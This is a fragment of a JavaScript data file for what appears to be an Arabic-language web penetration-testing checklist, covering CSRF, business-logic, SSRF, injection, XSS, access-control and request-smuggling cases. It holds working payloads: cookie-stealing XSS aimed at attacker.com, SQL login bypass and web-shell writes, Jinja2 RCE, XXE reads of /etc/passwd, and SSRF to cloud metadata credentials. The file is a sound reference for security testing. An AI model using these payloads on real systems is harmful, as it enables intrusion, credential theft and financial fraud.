{id:'rc13',name:'Race Condition — OTP Window Expansion',sev:'medium',tags:['race-condition','otp'],desc:'إرسال parallel OTP requests لتوسيع الـ window',detail:`<ul><li>ابعت نفس الـ OTP في parallel</li><li>هل بيقبل الـ requests كلها؟</li></ul>`},
{id:'rc14',name:'Race — Subscription Upgrade/Downgrade',sev:'high',tags:['race-condition','subscription'],desc:'Upgrade ثم downgrade في نفس الوقت',detail:`<ul><li>Upgrade للـ premium + استخدم feature في parallel</li></ul>`}
]}
,{id:'csrf',title:'CSRF Attacks',icon:'🎭',color:'#ea580c',items:[
{id:'cs01',name:'Token Missing on Sensitive Actions',sev:'high',tags:['csrf'],desc:'email change, password change, delete account بدون token',detail:`<ul><li>شوف كل sensitive actions</li><li>لو في token: جرب تحذفه أو تغيره</li></ul>`},
{id:'cs02',name:'CSRF Token Not Tied to Session',sev:'high',tags:['csrf','token'],desc:'الـ token صالح لأي session',detail:`<ul><li>امسك CSRF token من حسابك</li><li>استخدمه في request من حساب تاني</li></ul>`},
{id:'cs03',name:'SameSite=Lax Bypass via GET',sev:'high',tags:['csrf','samesite'],desc:'الـ action ممكن يتعمل بـ GET = SameSite=Lax مش كافي',detail:`<ul><li>جرب: <code>&lt;a href="target.com/action?param=x"&gt;</code></li></ul>`},
{id:'cs04',name:'Double Submit Cookie Bypass via Subdomain XSS',sev:'high',tags:['csrf','double-submit'],desc:'XSS في subdomain لزرع CSRF cookie معروف',detail:`<ul><li>XSS في sub.target.com → زرع csrf cookie</li><li>استخدم نفس القيمة في الـ body</li></ul>`},
{id:'cs05',name:'Origin Header Not Validated',sev:'high',tags:['csrf','origin'],desc:'الـ server مش بيتحقق من Origin أو Referer',detail:`<ul><li>احذف الـ Origin والـ Referer headers</li><li>لو الـ server قبل = vulnerable</li></ul>`},
{id:'cs06',name:'CSRF via JSON with text/plain',sev:'medium',tags:['csrf','content-type'],desc:'API بتقبل JSON بـ Content-Type text/plain',detail:`<ul><li>غير <code>Content-Type: application/json</code> لـ <code>text/plain</code></li></ul>`},
{id:'cs07',name:'CSRF Token Reuse Across Requests',sev:'medium',tags:['csrf','token'],desc:'نفس الـ CSRF token بيشتغل في كل الـ requests',detail:`<ul><li>امسك CSRF token من request</li><li>استخدمه في request تاني مختلف</li></ul>`},
{id:'cs08',name:'CSRF via multipart/form-data',sev:'medium',tags:['csrf','multipart'],desc:'استخدام multipart لتجاوز CSRF protection',detail:`<ul><li>لو الـ CSRF check على JSON Content-Type بس</li><li>غير لـ multipart/form-data</li></ul>`},
{id:'cs09',name:'Login CSRF — Force Login as Attacker',sev:'high',tags:['csrf','login'],desc:'إجبار الـ victim على تسجيل الدخول بـ account الأتاكر',detail:`<ul><li>لو الـ login form مش عليه CSRF protection</li><li>الـ victim بيبقى logged in بـ account الأتاكر</li><li>الأتاكر بيشوف activity الـ victim</li></ul>`},
{id:'cs10',name:'CSRF via Flash crossdomain.xml',sev:'medium',tags:['csrf','flash','cors'],desc:'crossdomain.xml بيسمح بـ cross-domain requests',detail:`<ul><li>جرب: <code>/crossdomain.xml</code></li><li>لو <code>allow-access-from domain="*"</code> = vulnerable</li></ul>`},
{id:'cs11',name:'CSRF — Referer Header Bypass',sev:'medium',tags:['csrf','referer'],desc:'تجاوز الـ Referer-based CSRF protection',detail:`<ul><li>جرب: احذف الـ Referer header</li><li>جرب: Referer يحتوي على الـ target domain كـ subdomain</li></ul>`}
]}
,{id:'bizlogic',title:'Business Logic Flaws',icon:'🧠',color:'#15803d',items:[
{id:'bl01',name:'Price Manipulation — Negative/Zero Values',sev:'critical',tags:['business-logic','financial'],desc:'تغيير سعر المنتج في الـ request',detail:`<ul><li>غير: <code>"price":-10</code>, <code>"price":0</code>, <code>"price":0.001</code></li><li>جرب integer overflow: <code>"price":2147483648</code></li></ul>`},
{id:'bl02',name:'Workflow Bypass — Skip Payment Step',sev:'critical',tags:['business-logic','workflow'],desc:'الانتقال من step 1 لـ step 3 مباشرة',detail:`<ul><li>ابعت request الـ step الأخير مباشرة</li><li>جرب replay الـ success response من order سابق</li></ul>`},
{id:'bl03',name:'Free Plan — Access to Paid API',sev:'high',tags:['business-logic','subscription'],desc:'الـ UI بيمنع بس الـ API مفتوحة',detail:`<ul><li>سجل بـ free account</li><li>دور على الـ paid endpoints من JS أو docs</li><li>ابعت request مباشرة</li></ul>`},
{id:'bl04',name:'Currency/Unit Confusion',sev:'critical',tags:['business-logic','financial'],desc:'الـ app بيخلط بين currencies أو units',detail:`<ul><li>Price بالـ dollars في الـ UI بس الـ API بتاخد cents</li><li><code>"amount":1</code> = بتدفع 1 cent</li><li>غير currency code: USD→IRR</li></ul>`},
{id:'bl05',name:'Discount Stacking → Negative Price',sev:'high',tags:['business-logic','discount'],desc:'تطبيق discounts متعددة = negative price',detail:`<ul><li>coupon 90% + voucher 90% = negative price</li><li>جرب كل combinations من الـ discounts</li></ul>`},
{id:'bl06',name:'TOCTOU — Modify State Between Check and Use',sev:'high',tags:['business-logic','toctou'],desc:'غير الـ state في الوقت الفاصل بين الـ check والـ action',detail:`<ul><li>apply coupon → change cart items قبل الـ charge</li><li>verify eligibility → change account type قبل الـ feature</li></ul>`},
{id:'bl07',name:'Invite System — Role Elevation',sev:'critical',tags:['business-logic','invite','privesc'],desc:'تغيير الـ role في invite قبل ما يتقبل',detail:`<ul><li>ابعت invite بـ role عادية وامسك الـ invite ID</li><li>قبل القبول: غير الـ role لـ admin</li></ul>`},
{id:'bl08',name:'Points/Credits — Negative Balance Loop',sev:'critical',tags:['business-logic','financial'],desc:'infinite credits من خلال الـ return logic',detail:`<ul><li>اشتري بـ 100 نقطة → return الشراء</li><li>لو الـ return بيضيف credits = infinite loop</li></ul>`},
{id:'bl09',name:'Hidden API Versions — No Security',sev:'critical',tags:['business-logic','api'],desc:'الـ API v1 لسه شغال بدون الـ security fixes',detail:`<ul><li>جرب: /api/v1/, /api/beta/, /api/internal/, /api/legacy/</li></ul>`},
{id:'bl10',name:'Self-Transfer → Double Credit',sev:'high',tags:['business-logic','financial'],desc:'send وتلقي من نفس الشخص',detail:`<ul><li>Transfer من A لـ B ثم cancel</li><li>هل A ترجعله + B لسه عنده؟</li></ul>`},
{id:'bl11',name:'Subscription Downgrade — Features Still Active',sev:'medium',tags:['business-logic','subscription'],desc:'downgrade بس الـ premium features بتفضل',detail:`<ul><li>downgrade للـ free plan أثناء استخدام feature</li><li>هل الـ feature بتكمل؟</li></ul>`},
{id:'bl12',name:'Referral Abuse — Self Referral',sev:'medium',tags:['business-logic','referral'],desc:'استخدام referral code بتاعك على account تاني بتاعك',detail:`<ul><li>هل في self-referral protection؟</li><li>هل ممكن تستخدم نفس الـ code أكتر من مرة؟</li></ul>`},
{id:'bl13',name:'Chargeback — Use Premium Then Refund',sev:'high',tags:['business-logic','financial'],desc:'اشتري premium → استخدم features → اطلب refund',detail:`<ul><li>في الفترة الفاصلة = ممكن تستخدم premium وانت مش دافع</li></ul>`},
{id:'bl14',name:'Free Item — Cart Logic Abuse',sev:'critical',tags:['business-logic','financial'],desc:'الحصول على items مجاناً بسبب منطق الـ cart',detail:`<ul><li>أضف item بسعر X + coupon 100% → أضف item تاني</li><li>هل الـ discount بيتطبق على الاتنين؟</li></ul>`},
{id:'bl15',name:'Negative Quantity Order',sev:'critical',tags:['business-logic','financial'],desc:'طلب quantity سالبة = شركة بتدفعلك',detail:`<ul><li><code>"quantity":-1</code></li><li>الـ total بيبقى negative</li></ul>`},
{id:'bl16',name:'Account Deletion → Re-registration → Old Data',sev:'high',tags:['business-logic','account-deletion'],desc:'إعادة التسجيل بنفس الإيميل = وصول لبيانات قديمة',detail:`<ul><li>سجل → احذف → سجل بنفس الإيميل</li><li>هل الـ old data لسه موجودة ومربوطة؟</li></ul>`},
{id:'bl17',name:'Trial Extension Abuse',sev:'medium',tags:['business-logic','trial'],desc:'تمديد الـ free trial بطرق غير مقصودة',detail:`<ul><li>غير الـ timezone أو الـ country</li><li>أضف credit card ثم أزله</li></ul>`},
{id:'bl18',name:'Insecure State in Cookie/LocalStorage',sev:'high',tags:['business-logic','cookie'],desc:'الـ role أو plan مخزن في cookie وممكن يتغير',detail:`<ul><li>شوف الـ cookies: <code>role=user</code>, <code>plan=free</code></li><li>غيرهم وشوف لو الـ server بيصدقهم</li></ul>`},
{id:'bl19',name:'Feature Lock Bypass via Direct URL',sev:'high',tags:['business-logic','url'],desc:'الـ feature locked في الـ UI بس الـ URL مباشرة بيشتغل',detail:`<ul><li>جرب الوصول المباشر لـ locked feature URL</li><li>الـ lock بس في الـ frontend؟</li></ul>`},
{id:'bl20',name:'Pagination — Access Hidden Records',sev:'medium',tags:['business-logic','pagination'],desc:'تغيير pagination params لعرض records مخفية',detail:`<ul><li>جرب: <code>?page=-1</code>, <code>?offset=-100</code></li><li>جرب: <code>?limit=99999</code></li></ul>`},
{id:'bl22',name:'Shipping Cost Manipulation',sev:'high',tags:['business-logic','financial'],desc:'تغيير shipping cost في الـ request',detail:`<ul><li>امسك الـ checkout request</li><li>غير: <code>"shipping_cost":0</code></li></ul>`},
{id:'bl23',name:'Tax Calculation Bypass',sev:'high',tags:['business-logic','financial'],desc:'تجاوز الـ tax calculation',detail:`<ul><li>غير: <code>"tax":0</code>, <code>"tax_rate":0</code></li><li>بعض الـ apps بتثق في الـ client-side tax</li></ul>`},
{id:'bl24',name:'Buy Now Pay Later — Infinite Debt',sev:'high',tags:['business-logic','financial'],desc:'استغلال BNPL logic لشراء بدون حد',detail:`<ul><li>هل في حد للـ debt؟</li><li>هل ممكن تتجاوز الـ credit limit بـ parallel requests؟</li></ul>`},
{id:'bl25',name:'Loyalty Points — Manipulation on Return',sev:'high',tags:['business-logic','financial'],desc:'الـ return بيعيد points أكتر من اللي اتصرف',detail:`<ul><li>اشتري بـ points → return الشراء → هل الـ points ترجعت كاملة + extra؟</li></ul>`}
]}
,{id:'ssrf',title:'SSRF Attacks',icon:'🌍',color:'#0369a1',items:[
{id:'ss01',name:'AWS IMDSv1 → IAM Credentials',sev:'critical',tags:['ssrf','aws'],desc:'SSRF لـ AWS metadata = IAM credentials',detail:`<ul><li><code>http://169.254.169.254/latest/meta-data/iam/security-credentials/role</code></li><li>استخدم الـ credentials للوصول لـ AWS services</li></ul>`},
{id:'ss02',name:'GCP Metadata Server',sev:'critical',tags:['ssrf','gcp'],desc:'SSRF لـ GCP metadata',detail:`<ul><li><code>http://metadata.google.internal/computeMetadata/v1/</code></li><li>Header: <code>Metadata-Flavor: Google</code></li><li>الهدف: <code>/service-accounts/default/token</code></li></ul>`},
{id:'ss03',name:'Azure IMDS — Identity Token',sev:'critical',tags:['ssrf','azure'],desc:'SSRF لـ Azure IMDS',detail:`<ul><li><code>http://169.254.169.254/metadata/identity/oauth2/token?api-version=2018-02-01</code></li><li>Header: <code>Metadata: true</code></li></ul>`},
{id:'ss04',name:'Internal Service Discovery',sev:'critical',tags:['ssrf','internal'],desc:'الوصول لـ internal services',detail:`<ul><li>Redis: <code>http://localhost:6379</code></li><li>Postgres: <code>http://localhost:5432</code></li><li>Elasticsearch: <code>http://localhost:9200</code></li><li>Kubernetes API: <code>http://localhost:8080</code></li></ul>`},
{id:'ss05',name:'SSRF via Redirect Chain Bypass',sev:'high',tags:['ssrf','redirect'],desc:'تجاوز SSRF filters باستخدام open redirect',detail:`<ul><li><code>https://trusted.com/redirect?url=http://169.254.169.254/</code></li><li>Protocol: <code>dict://</code>, <code>gopher://</code></li></ul>`},
{id:'ss06',name:'SSRF via PDF Generation',sev:'critical',tags:['ssrf','pdf'],desc:'HTML-to-PDF generator بيفتح URLs',detail:`<ul><li><code>&lt;iframe src="http://169.254.169.254/"&gt;&lt;/iframe&gt;</code></li><li><code>&lt;img src="http://attacker.com/"&gt;</code></li></ul>`},
{id:'ss07',name:'SSRF via SVG Upload',sev:'critical',tags:['ssrf','svg'],desc:'SVG file بيحتوي على external reference',detail:`<ul><li><code>&lt;svg&gt;&lt;image href="http://attacker.com/x"/&gt;&lt;/svg&gt;</code></li></ul>`},
{id:'ss08',name:'SSRF via Webhook URL',sev:'critical',tags:['ssrf','webhook'],desc:'الـ app بيبعت requests لـ URL تحدده',detail:`<ul><li>جرب: <code>http://169.254.169.254/</code></li><li>جرب: <code>file:///etc/passwd</code></li></ul>`},
{id:'ss09',name:'SSRF via Avatar URL',sev:'critical',tags:['ssrf','avatar'],desc:'الـ app بيفتح الـ avatar URL server-side',detail:`<ul><li>ابعت URL بدل رفع file</li><li>جرب: <code>http://169.254.169.254/</code></li></ul>`},
{id:'ss10',name:'SSRF → Redis → RCE via Gopher',sev:'critical',tags:['ssrf','redis','rce'],desc:'SSRF → gopher:// → Redis → RCE',detail:`<ul><li><code>gopher://127.0.0.1:6379/...</code></li><li>كتابة cron job أو SSH authorized_keys</li><li>استخدم Gopherus tool</li></ul>`},
{id:'ss11',name:'localhost Bypass Techniques',sev:'high',tags:['ssrf','bypass'],desc:'الـ filter بيبلوك 127.0.0.1 بس مش localhost',detail:`<ul><li>جرب: <code>localhost</code>, <code>127.0.0.1</code>, <code>0.0.0.0</code></li><li>جرب: <code>[::]</code>, <code>[::1]</code></li><li>Decimal IP: <code>2130706433</code> = 127.0.0.1</li><li>Hex: <code>0x7f000001</code></li></ul>`},
{id:'ss12',name:'Blind SSRF via DNS',sev:'high',tags:['ssrf','blind','oob'],desc:'Blind SSRF عبر DNS lookup',detail:`<ul><li>استخدم interactsh أو Burp Collaborator</li><li>جرب: <code>http://xyz.attacker.com</code></li></ul>`},
{id:'ss13',name:'SSRF via XML Import',sev:'critical',tags:['ssrf','xml','xxe'],desc:'Import XML file بيعمل SSRF',detail:`<ul><li>ارفع XML: <code>&lt;!ENTITY xxe SYSTEM "http://169.254.169.254/"&gt;</code></li></ul>`},
{id:'ss14',name:'SSRF via URL in JSON',sev:'high',tags:['ssrf','json'],desc:'URL parameter في JSON بيتفتح server-side',detail:`<ul><li>دور على: <code>url</code>, <code>link</code>, <code>src</code>, <code>href</code>, <code>callback</code></li><li>ابعت internal URLs</li></ul>`},
{id:'ss15',name:'SSRF via HTTP Redirect in Upload',sev:'high',tags:['ssrf','redirect','file-upload'],desc:'الـ server بيتبع الـ redirects في الـ upload',detail:`<ul><li>ارفع file URL بيعمل redirect لـ internal IP</li><li>جرب: 301, 302, 307 redirects</li></ul>`}
]}
,{id:'injection',title:'Injection Attacks',icon:'💉',color:'#be123c',items:[
{id:'inj01',name:'SQL Injection — Login Bypass',sev:'critical',tags:['sqli','login'],desc:'حقن SQL في login',detail:`<ul><li>جرب: <code>' OR '1'='1</code></li><li>جرب: <code>admin'--</code></li><li>جرب: <code>' OR 1=1--</code></li></ul>`},
{id:'inj02',name:'SQL Injection — UNION Data Extraction',sev:'critical',tags:['sqli','data-exfil'],desc:'استخراج بيانات من الـ DB',detail:`<ul><li>UNION-based: <code>' UNION SELECT username,password FROM users--</code></li><li>Error-based, Blind boolean, Time-based</li><li>استخدم sqlmap</li></ul>`},
{id:'inj03',name:'SQL Injection — FILE WRITE → Web Shell',sev:'critical',tags:['sqli','rce'],desc:'SQL injection لكتابة web shell',detail:`<ul><li><code>' INTO OUTFILE '/var/www/html/shell.php' FIELDS TERMINATED BY ''</code></li><li>يحتاج FILE privilege في MySQL</li></ul>`},
{id:'inj04',name:'NoSQL Injection — Auth Bypass',sev:'critical',tags:['nosql','injection','ato'],desc:'حقن NoSQL operators',detail:`<ul><li>JSON: <code>{"username":{"$ne":""},"password":{"$ne":""}}</code></li><li>Form: <code>username[$ne]=x&amp;password[$ne]=x</code></li></ul>`},
{id:'inj05',name:'SSTI → RCE',sev:'critical',tags:['ssti','rce'],desc:'حقن template expressions → code execution',detail:`<ul><li>جرب: <code>{{7*7}}</code> → لو 49 = Jinja2</li><li>Jinja2 RCE: <code>{{config.__class__.__init__.__globals__['os'].popen('id').read()}}</code></li><li>استخدم tplmap</li></ul>`},
{id:'inj06',name:'LDAP Injection — Auth Bypass',sev:'critical',tags:['ldap','injection'],desc:'حقن LDAP في login',detail:`<ul><li><code>*)(uid=*))(|(uid=*</code></li><li><code>admin)(&amp;)</code></li></ul>`},
{id:'inj07',name:'XPath Injection',sev:'high',tags:['xpath','injection'],desc:'حقن XPath لسرقة XML data',detail:`<ul><li><code>' or '1'='1</code></li><li>Blind: boolean conditions</li></ul>`},
{id:'inj08',name:'XXE — File Read',sev:'critical',tags:['xxe','injection'],desc:'حقن XML external entities لقراءة ملفات',detail:`<ul><li><code>&lt;!DOCTYPE foo [&lt;!ENTITY xxe SYSTEM "file:///etc/passwd"&gt;]&gt;</code></li><li>جرب في: XML uploads, SOAP endpoints, SVG, DOCX</li></ul>`},
{id:'inj09',name:'XXE → SSRF',sev:'critical',tags:['xxe','ssrf'],desc:'حقن XXE للـ SSRF',detail:`<ul><li><code>&lt;!ENTITY xxe SYSTEM "http://169.254.169.254/"&gt;</code></li><li>Blind: OOB exfiltration عبر DNS</li></ul>`},
{id:'inj10',name:'HTML Injection → Phishing',sev:'medium',tags:['html-injection','phishing'],desc:'حقن HTML لعرض phishing content',detail:`<ul><li>جرب في profile, comments, notifications</li><li><code>&lt;h1&gt;Session expired&lt;/h1&gt;&lt;form action="evil.com"&gt;</code></li></ul>`},
{id:'inj11',name:'Email Header Injection',sev:'high',tags:['email','injection'],desc:'حقن headers في الـ emails',detail:`<ul><li>في الـ name: <code>John\r\nBcc:attacker@evil.com</code></li><li>الـ impact: spam, phishing من domain موثوق</li></ul>`},
{id:'inj12',name:'OS Command Injection',sev:'critical',tags:['cmdi','rce'],desc:'حقن OS commands في الـ input',detail:`<ul><li>جرب: <code>; id</code>, <code>| id</code>, <code>'id'</code></li><li>دور على: ping, nslookup, file operations</li><li>Blind: <code>; sleep 5</code> وقِس الـ response time</li></ul>`},
{id:'inj13',name:'CSV Formula Injection',sev:'medium',tags:['csv','injection'],desc:'حقن formulas في exported CSV',detail:`<ul><li><code>=cmd|'/C calc'!A0</code></li><li><code>=HYPERLINK("http://evil.com?x="&amp;A1)</code></li></ul>`},
{id:'inj14',name:'ImageMagick RCE',sev:'critical',tags:['imagemagick','rce'],desc:'ثغرة في ImageMagick → RCE',detail:`<ul><li>CVE-2016-3714 (ImageTragick)</li><li>MVG injection في الـ image file</li></ul>`},
{id:'inj15',name:'Zip Slip → Web Shell',sev:'critical',tags:['zip-slip','rce'],desc:'Zip file بيحتوي على path traversal',detail:`<ul><li>ضع في الـ zip: <code>../../webroot/shell.php</code></li><li>استخدم evilzip tool</li></ul>`},
{id:'inj16',name:'CRLF Injection → Header Injection',sev:'high',tags:['crlf','injection'],desc:'حقن CRLF لإضافة headers',detail:`<ul><li>في URL: <code>%0d%0aSet-Cookie:evil=value</code></li><li>الـ impact: session fixation, reflected XSS</li></ul>`},
{id:'inj18',name:'ReDoS — Regex Denial of Service',sev:'medium',tags:['redos','dos'],desc:'input يسبب catastrophic backtracking',detail:`<ul><li>دور على validation fields: email, phone</li><li>جرب: <code>aaaaaaaaaaaaaaaaaaaaaaaa!</code></li></ul>`},
{id:'inj19',name:'Server-Side Template Injection via Error Pages',sev:'high',tags:['ssti','injection'],desc:'الـ error page بتعمل render للـ input كـ template',detail:`<ul><li>جرب في 404: <code>/page/{{7*7}}</code></li><li>جرب في search fields, notification messages</li></ul>`},
{id:'inj20',name:'XPath Injection — Blind',sev:'high',tags:['xpath','blind'],desc:'Blind XPath injection',detail:`<ul><li>استخدم boolean conditions لاستخراج البيانات</li><li><code>' and substring(//user[1]/password,1,1)='a</code></li></ul>`}
]}
,{id:'xss',title:'XSS — All Types',icon:'🖥️',color:'#c026d3',items:[
{id:'xss01',name:'Reflected XSS',sev:'high',tags:['xss','reflected'],desc:'حقن script في URL parameter',detail:`<ul><li>جرب: <code>&lt;script&gt;alert(1)&lt;/script&gt;</code></li><li>جرب: <code>&lt;img src=x onerror=alert(1)&gt;</code></li><li>جرب: <code>javascript:alert(1)</code></li></ul>`},
{id:'xss02',name:'Stored XSS — Profile/Comments',sev:'high',tags:['xss','stored'],desc:'حقن script بيتخزن ويتنفذ على كل users',detail:`<ul><li>في profile, comments, bio, username</li><li>Payload: <code>&lt;script&gt;fetch('https://attacker.com/?c='+document.cookie)&lt;/script&gt;</code></li></ul>`},
{id:'xss03',name:'DOM-based XSS',sev:'high',tags:['xss','dom'],desc:'الـ JS code بيكتب الـ URL parameter في الـ DOM بدون sanitization',detail:`<ul><li>دور على: <code>innerHTML</code>, <code>document.write</code>, <code>eval</code></li><li>جرب: <code>#&lt;img src=x onerror=alert(1)&gt;</code></li></ul>`},
{id:'xss04',name:'XSS via SVG/HTML File Upload',sev:'high',tags:['xss','file-upload'],desc:'رفع SVG/HTML يحتوي على XSS',detail:`<ul><li>SVG: <code>&lt;svg onload="fetch('https://attacker.com/?c='+document.cookie)"&gt;&lt;/svg&gt;</code></li></ul>`},
{id:'xss05',name:'Blind XSS — Admin Panel',sev:'critical',tags:['xss','blind'],desc:'XSS بيتنفذ في الـ admin panel',detail:`<ul><li>في support tickets, user-agent, feedback forms</li><li>استخدم: XSS Hunter</li></ul>`},
{id:'xss06',name:'XSS via Markdown/WYSIWYG',sev:'high',tags:['xss','markdown'],desc:'حقن XSS في الـ rich text editor',detail:`<ul><li>جرب: <code>[Click](javascript:alert(1))</code></li><li>جرب: <code>&lt;a href="javascript:alert(1)"&gt;</code></li></ul>`},
{id:'xss07',name:'XSS via postMessage',sev:'high',tags:['xss','postmessage'],desc:'الـ app بيثق في postMessage من أي origin',detail:`<ul><li>شوف <code>window.addEventListener("message")</code></li><li>هل بيتحقق من الـ origin؟</li></ul>`},
{id:'xss08',name:'XSS in Error Messages',sev:'medium',tags:['xss','error'],desc:'الـ error messages بتعكس الـ input بدون encoding',detail:`<ul><li>في الـ 404 pages, validation errors</li><li>جرب: حط XSS في الـ input المتوقع يظهر في error</li></ul>`},
{id:'xss09',name:'mXSS — Mutation-based XSS',sev:'high',tags:['xss','mutation'],desc:'الـ sanitizer بيحول payload إلى valid XSS بعد الـ parsing',detail:`<ul><li>جرب: <code>&lt;noscript&gt;&lt;p title="&lt;/noscript&gt;&lt;img src=x onerror=alert(1)&gt;</code></li></ul>`},
{id:'xss10',name:'XSS via JSON Response Rendered as HTML',sev:'high',tags:['xss','json'],desc:'الـ JSON response بيتعرض كـ HTML',detail:`<ul><li>لو الـ API بترجع <code>Content-Type: text/html</code> بدل <code>application/json</code></li></ul>`},
{id:'xss11',name:'XSS via HTTP Response Headers',sev:'high',tags:['xss','headers'],desc:'حقن XSS في response headers',detail:`<ul><li>X-Error-Message مش sanitized</li><li>Content-Type header reflected بدون encode</li></ul>`},
{id:'xss12',name:'Self-XSS + CSRF → Stored XSS on Victim',sev:'high',tags:['xss','csrf','chain'],desc:'Self-XSS بيتحول لـ stored XSS عبر CSRF',detail:`<ul><li>CSRF يخلي الـ victim يحط XSS في profile بتاعه</li></ul>`}
]}
,{id:'access',title:'Access Control & Auth Bypass',icon:'🚧',color:'#b45309',items:[
{id:'ac01',name:'Path Traversal — URL Parsing Confusion',sev:'critical',tags:['path-traversal','bypass'],desc:'تجاوز access control بفرق في parsing',detail:`<ul><li>جرب: <code>/admin/./users</code></li><li><code>/ADMIN/users</code> (case)</li><li><code>/admin;param=x/users</code></li><li><code>/%61dmin/users</code> (URL encoding)</li></ul>`},
{id:'ac02',name:'IP Restriction Bypass via Headers',sev:'high',tags:['bac','ip-restriction'],desc:'تجاوز IP-based restrictions',detail:`<ul><li><code>X-Forwarded-For: 127.0.0.1</code></li><li><code>X-Real-IP: 10.0.0.1</code></li><li><code>Client-IP: 127.0.0.1</code></li></ul>`},
{id:'ac03',name:'Insecure Deserialization',sev:'critical',tags:['deserialization','rce'],desc:'تعديل serialized object في cookie/session',detail:`<ul><li>PHP serialize, Python pickle, Java serialize</li><li>Java: استخدم ysoserial للـ gadget chains</li></ul>`},
{id:'ac04',name:'HTTP Method Override',sev:'high',tags:['bac','method'],desc:'تجاوز method restrictions',detail:`<ul><li><code>X-HTTP-Method-Override: DELETE</code></li><li><code>X-Method-Override: PUT</code></li></ul>`},
{id:'ac05',name:'Feature Flag Bypass',sev:'high',tags:['feature-flags'],desc:'تفعيل features مخفية',detail:`<ul><li><code>?beta=true</code>, <code>?debug=1</code>, <code>?staff=1</code></li><li>غير User-Agent لـ internal tools</li></ul>`},
{id:'ac06',name:'S3 Bucket — Public Read/Write',sev:'critical',tags:['aws','s3'],desc:'S3 bucket بتسمح بـ public access',detail:`<ul><li><code>aws s3 ls s3://bucket --no-sign-request</code></li><li><code>aws s3 cp evil.html s3://bucket/ --no-sign-request</code></li></ul>`},
{id:'ac07',name:'Dependency Confusion Attack',sev:'critical',tags:['supply-chain'],desc:'رفع package بنفس اسم internal package',detail:`<ul><li>دور في JS/Python files على internal package names</li><li>ارفع package بنفس الاسم على npm/pypi</li></ul>`},
{id:'ac08',name:'Forced Browsing — Admin/Debug Pages',sev:'critical',tags:['forced-browsing','admin'],desc:'صفحات admin أو debug غير مرتبطة',detail:`<ul><li>جرب: /admin, /console, /actuator/env</li><li>Spring Boot: /actuator/dump, /actuator/trace</li></ul>`},
{id:'ac09',name:'File Upload — PHP Shell via Bypass',sev:'critical',tags:['file-upload','rce'],desc:'رفع PHP shell بتجاوز الـ validation',detail:`<ul><li>غير Content-Type لـ image/jpeg</li><li>Double extension: shell.php.jpg</li><li>Null byte: shell.php%00.jpg</li><li>Magic bytes في أول الملف</li></ul>`},
{id:'ac10',name:'Kubernetes API Server Exposed',sev:'critical',tags:['kubernetes','cloud'],desc:'K8s API accessible من الـ internet',detail:`<ul><li>جرب: <code>https://target.com:6443</code></li><li><code>GET /api/v1/secrets</code></li></ul>`},
{id:'ac11',name:'Docker Remote API Exposed',sev:'critical',tags:['docker','cloud'],desc:'Docker daemon API بدون auth',detail:`<ul><li><code>http://target.com:2375/v1.24/containers/json</code></li></ul>`},
{id:'ac12',name:'Firebase Public Rules',sev:'critical',tags:['firebase','cloud'],desc:'Firebase بيسمح بـ public read/write',detail:`<ul><li><code>GET https://app.firebaseio.com/.json</code></li></ul>`},
{id:'ac13',name:'Elasticsearch Unauthenticated',sev:'critical',tags:['elasticsearch','cloud'],desc:'Elasticsearch مكشوف بدون auth',detail:`<ul><li><code>http://target.com:9200/_cat/indices</code></li><li><code>GET /_all/_search</code></li></ul>`},
{id:'ac14',name:'GraphQL — Introspection Enabled',sev:'medium',tags:['graphql','info-disclosure'],desc:'Introspection بيكشف كل الـ schema',detail:`<ul><li>استخدم introspection لاكتشاف hidden queries وmutations</li></ul>`},
{id:'ac15',name:'GraphQL — Mutation Without Auth',sev:'critical',tags:['graphql','privesc'],desc:'Mutations مش محمية',detail:`<ul><li>دور على: updateUserRole, verifyAccount, grantAccess</li><li>نفذها كـ regular user</li></ul>`},
{id:'ac16',name:'GraphQL — Batching Rate Limit Bypass',sev:'high',tags:['graphql','rate-limit'],desc:'إرسال 1000 query في request واحد',detail:`<ul><li>ابعت batch requests لـ brute force passwords أو OTPs</li></ul>`},
{id:'ac17',name:'WebSocket — No Authorization Check',sev:'high',tags:['websocket','bac'],desc:'الـ WebSocket messages مش بتتعمل لها auth check',detail:`<ul><li>جرب تغيير الـ IDs في الـ messages</li><li>جرب تبعت messages من غير auth</li></ul>`},
{id:'ac18',name:'CSP Bypass via JSONP',sev:'high',tags:['csp','bypass'],desc:'تجاوز CSP باستخدام JSONP endpoint',detail:`<ul><li><code>&lt;script src="https://trusted.com/jsonp?callback=alert(1)"&gt;</code></li></ul>`},
{id:'ac19',name:'Clickjacking — Basic',sev:'medium',tags:['clickjacking'],desc:'الصفحة ممكن تتحط في iframe',detail:`<ul><li>شوف: X-Frame-Options, CSP frame-ancestors</li><li>جرب: <code>&lt;iframe src="https://target.com/sensitive"&gt;&lt;/iframe&gt;</code></li></ul>`},
{id:'ac20',name:'Clickjacking → Email Change → ATO',sev:'critical',tags:['clickjacking','ato'],desc:'Clickjacking على صفحة تغيير الإيميل',detail:`<ul><li>iframe على change email page</li><li>victim بيغير إيميله للأتاكر بدون ما يعرف</li></ul>`},
{id:'ac21',name:'Clickjacking — Double Click Attack',sev:'high',tags:['clickjacking'],desc:'Double-click لتجاوز confirmation dialogs',detail:`<ul><li>الـ click الأول على الـ attacker page</li><li>الـ click التاني على الـ iframe</li></ul>`},
{id:'ac22',name:'Open Redirect',sev:'medium',tags:['open-redirect'],desc:'redirect parameter بيوجه لأي URL',detail:`<ul><li>دور على: redirect=, next=, url=, return=</li><li>جرب: <code>?redirect=https://evil.com</code></li><li>جرب: <code>?redirect=//evil.com</code></li></ul>`},
{id:'ac24',name:'JWT Accepted Without Verification',sev:'critical',tags:['jwt','signature'],desc:'الـ server بيقبل الـ JWT بدون التحقق',detail:`<ul><li>غير أي حاجة في الـ payload</li><li>لو الـ server قبل = مش بيتحقق</li></ul>`}
]}
,{id:'http',title:'HTTP Protocol Attacks',icon:'📨',color:'#6d28d9',items:[
{id:'hdr01',name:'HTTP Request Smuggling — CL.TE',sev:'critical',tags:['smuggling'],desc:'Frontend CL, Backend TE',detail:`<ul><li>استخدم HTTP Request Smuggler (Burp extension)</li><li>الـ impact: bypass WAF, admin access, session hijacking</li></ul>`},
{id:'hdr02',name:'HTTP Request Smuggling — TE.CL',sev:'critical',tags:['smuggling'],desc:'Frontend TE, Backend CL',detail:`<ul><li>نفس الفكرة عكسياً</li><li>استخدم Burp HTTP Request Smuggler</li></ul>`},
{id:'hdr03',name:'HTTP/2 Downgrade → Request Smuggling',sev:'critical',tags:['http2','smuggling'],desc:'Frontend HTTP/2, Backend HTTP/1.1',detail:`<ul><li>حقن headers في HTTP/2 بتتحول لـ body في HTTP/1.1</li></ul>`},
